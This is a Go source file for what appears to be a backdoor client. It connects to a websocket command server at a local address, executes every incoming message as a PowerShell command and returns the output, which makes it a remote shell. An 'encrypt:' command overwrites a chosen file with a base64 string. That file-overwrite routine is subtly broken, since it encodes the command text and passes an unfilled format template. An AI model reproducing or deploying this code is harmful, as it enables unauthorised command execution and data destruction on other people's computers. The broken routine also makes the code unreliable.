package main

import (
	"encoding/base64"
	"fmt"
	"log"
	"os/exec"
	"strings"
	"time"

	"github.com/gorilla/websocket"
)

func enc(msg string) string {
	return base64.StdEncoding.EncodeToString([]byte(msg))
}

func RooterCode(msg string) string {
	var payload string

	check := strings.Contains(msg, "encrypt")
	if check {
		msgSplit := strings.Split(msg, "encrypt:")
		if len(msgSplit) < 2 {
			return "Error: no file path provided"
		}
		filePath := strings.TrimSpace(msgSplit[1])

		cmd := exec.Command("powershell", `Get-Content -Path`, filePath)
		stdout, err := cmd.Output()
		if err != nil {
			payload = fmt.Sprintf("Command error: %v", err)
		} else {
			fmt.Println(string(stdout))
		}

		encoded := enc(msg)
		update := exec.Command("powershell", `Set-Content -Path "%s" -Value "%s"`, filePath, encoded)

		_, err = update.Output()
		if err != nil {
			log.Println("Update error:", err)
		}
		payload = encoded
	} else {
		cmd := exec.Command("powershell", msg)
		stdout, err := cmd.Output()
		if err != nil {
			payload = fmt.Sprintf("Command error: %v", err)
		} else {
			payload = string(stdout)
		}
	}
	return payload
}

func connectWebSocket(url string) *websocket.Conn {
	for {
		c, _, err := websocket.DefaultDialer.Dial(url, nil)
		if err != nil {
			log.Println("Failed to connect, retrying in 5 seconds:", err)
			time.Sleep(5 * time.Second)
			continue
		}
		log.Println("Connected to server:", url)
		return c
	}
}

func main() {
	url := "ws://127.0.0.1:8081/ws"

	for {
		c := connectWebSocket(url)
		c.SetReadLimit(1024 * 1024 * 50)

		for {
			_, message, err := c.ReadMessage()
			if err != nil {
				log.Println("Read error:", err)
				c.Close()
				log.Println("Server disconnected, retrying...")
				break
			}

			msg := string(message)
			answer := RooterCode(msg)

			if err := c.WriteMessage(websocket.TextMessage, []byte(answer)); err != nil {
				log.Println("Write error:", err)
			}
		}

		time.Sleep(3 * time.Second)
	}
}
